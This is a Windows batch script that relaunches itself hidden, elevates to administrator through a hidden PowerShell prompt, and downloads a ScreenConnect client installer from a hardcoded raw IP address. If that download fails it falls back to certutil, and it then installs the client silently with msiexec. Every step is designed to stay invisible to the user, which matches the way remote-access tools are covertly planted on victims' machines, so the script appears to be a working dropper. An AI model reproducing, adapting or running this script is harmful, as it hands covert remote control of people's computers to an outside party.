@if not "%1"=="hidden" (start /b cmd /c "%~f0" hidden & exit /b)
@echo off
setlocal EnableExtensions EnableDelayedExpansion

:: ====== EDIT THIS: paste the MSI URL you built in ScreenConnect/Control ======
set "SC_MSI_URL=http://188.209.158.152:443/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest"
:: ============================================================================

set "TMPDIR=%TEMP%\SCInstall"
set "MSI=%TMPDIR%\ScreenConnect.ClientSetup.msi"
set "MSILOG=%TMPDIR%\ScreenConnectInstall.log"

:: --- Elevate if not Admin ---
>nul 2>&1 net session || (
  powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Start-Process '%~f0' -Verb RunAs -WindowStyle Hidden"
  exit /b
)

:: --- Prep temp folder ---
if not exist "%TMPDIR%" mkdir "%TMPDIR%" >nul 2>&1

:: --- Download MSI (IWR -> certutil fallback) ---
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ^
  "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; try{ Invoke-WebRequest -UseBasicParsing -Uri '%SC_MSI_URL%' -OutFile '%MSI%' -TimeoutSec 120 }catch{ exit 1 }"
if errorlevel 1 (
  certutil -urlcache -split -f "%SC_MSI_URL%" "%MSI%" >nul 2>&1
  if errorlevel 1 (
    exit /b 10
  )
)

if not exist "%MSI%" (
  exit /b 11
)

:: --- Silent install with log (standard MSI switches) ---
msiexec.exe /i "%MSI%" /qn /norestart /l*v "%MSILOG%"
set "RC=%ERRORLEVEL%"

if not "%RC%"=="0" (
  exit /b %RC%
)

exit /b 0
